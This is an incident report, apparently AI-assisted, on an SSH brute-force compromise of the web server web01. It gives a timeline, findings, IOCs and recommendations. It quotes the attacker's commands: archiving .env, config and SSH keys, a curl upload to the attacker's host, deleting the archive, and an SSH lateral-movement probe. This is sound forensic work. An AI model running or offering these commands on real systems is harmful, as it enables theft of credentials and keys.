All 9 claims accepted. Here is the full incident report.

---

# Incident Report — web01 Compromise

## Executive Summary

The Ubuntu web server **web01** was compromised on **April 13** via SSH brute-force against the `deploy` service account. The attacker exfiltrated application secrets, configuration files, and SSH private keys, then attempted to pivot to an internal host. No persistence was installed and no privilege escalation occurred.

---

## Timeline of Events

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 – 02:13:15 | 46 automated SSH password-guessing attempts against `deploy` from **198.51.100.147** (auth.log lines 225–270) |
| 02:13:22 | Successful SSH password login as `deploy` from 198.51.100.147 (auth.log line 271) |
| ~02:13–02:37 | Attacker reconnaissance: `id`, `uname -a`, `cat /etc/passwd` (bash_history lines 14–16) |
| ~02:15–02:30 | Attacker reads `/var/www/shop/.env` and creates `/tmp/.c.tgz` containing `.env`, `config/`, and `.ssh/` (bash_history lines 18–19) |
| ~02:30 | Exfiltration: `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u` (bash_history line 20) |
| ~02:30 | Anti-forensics: `rm -f /tmp/.c.tgz` (bash_history line 21) |
| ~02:35 | Lateral movement attempt: `ssh deploy@10.20.0.31 'hostname; id'` using stolen ed25519 key (bash_history line 23) |
| 02:37:42 | Attacker session closed (auth.log line 275) |

---

## Findings

### CONFIRMED (verified against evidence)

1. **SSH Brute-Force (c1)** — 198.51.100.147 launched 46 failed SSH password attempts against the `deploy` account in ~2 minutes at automated 3-second intervals. *Confidence: CONFIRMED. Evidence: auth.log lines 225–270. Independently verified.*

2. **Successful Compromise (c2)** — The same IP successfully authenticated as `deploy` via password immediately after the brute-force campaign. The session lasted approximately 24 minutes. *Confidence: CONFIRMED. Evidence: auth.log line 271. Independently verified.*

3. **Data Exfiltration (c3)** — The attacker archived three sensitive targets into `/tmp/.c.tgz`:
   - `/var/www/shop/.env` — likely contains database credentials, API keys, and application secrets
   - `/var/www/shop/config` — application configuration directory
   - `/home/deploy/.ssh` — SSH private keys for the deploy account
   
   The archive was uploaded to `http://198.51.100.147:8000/u` via curl. *Confidence: CONFIRMED. Evidence: deploy/.bash_history lines 19–20. Cited, not machine-re-checked.*

4. **Lateral Movement Attempt (c4)** — The attacker used the deploy account's ed25519 SSH key to connect to internal host **10.20.0.31** (with StrictHostKeyChecking disabled), running `hostname; id` for recon. *Confidence: CONFIRMED. Evidence: deploy/.bash_history line 23. Cited, not machine-re-checked.*

5. **Anti-Forensics (c5)** — The staging archive `/tmp/.c.tgz` was deleted after exfiltration. *Confidence: CONFIRMED. Evidence: deploy/.bash_history line 21. Cited, not machine-re-checked.*

### INFERENCES (supported by evidence but not independently verifiable)

6. **No Persistence Installed (c6)** — A full persistence scan found no cron jobs, systemd units, authorized_keys backdoors, new user accounts, shell init modifications, or ld.so.preload entries. The attacker's goals appear to have been data theft and lateral movement, not long-term access. *Confidence: Inference.*

7. **No Privilege Escalation (c7)** — All 4 sudo events in auth.log belong to `alice` performing routine admin tasks. No sudo activity by `deploy` was recorded. The attacker operated entirely within deploy's unprivileged context. *Confidence: Inference.*

8. **Weak Password (c8)** — The brute-force succeeded in only 46 attempts (~2 minutes), and the account accepted password-based SSH authentication. This strongly suggests a weak or commonly-used password. *Confidence: Inference.*

9. **Initial Access Vector (c9)** — SSH password brute-force from 198.51.100.147. The attack occurred at 02:11 UTC, an off-hours time consistent with automated tooling. *Confidence: Inference.*

---

## What Was Taken

**Yes, data was exfiltrated.** The attacker stole:

| Data | Risk |
|---|---|
| `/var/www/shop/.env` | Database credentials, API keys, application secrets — **critical** |
| `/var/www/shop/config/` | Application configuration — may contain additional secrets |
| `/home/deploy/.ssh/` | SSH private keys — enables impersonation of `deploy` on any host that trusts this key, including **10.20.0.31** which the attacker already probed |

---

## IOC Summary

| IOC | Type | Context |
|---|---|---|
| `198.51.100.147` | Attacker IP | Brute-force source, C2/exfil server |
| `http://198.51.100.147:8000/u` | Exfiltration URL | curl upload endpoint |
| `10.20.0.31` | Lateral movement target | Internal host probed via SSH |
| `/tmp/.c.tgz` | Staging artifact | Deleted exfiltration archive |

---

## Recommendations

1. **Immediately** rotate all credentials in `/var/www/shop/.env` (database passwords, API keys, etc.)
2. **Immediately** revoke and regenerate the `deploy` SSH keypair; remove the old public key from all authorized_keys files across the estate (especially 10.20.0.31)
3. **Investigate 10.20.0.31** for signs of compromise — the attacker ran `hostname; id` there
4. Disable SSH password authentication for all accounts; enforce public-key-only auth
5. Implement fail2ban or equivalent rate-limiting on SSH
6. Consider removing or renaming the `deploy` service account and replacing it with a more restricted deployment mechanism
7. Review whether the web application's `.env` file needs to be readable by the deploy user at all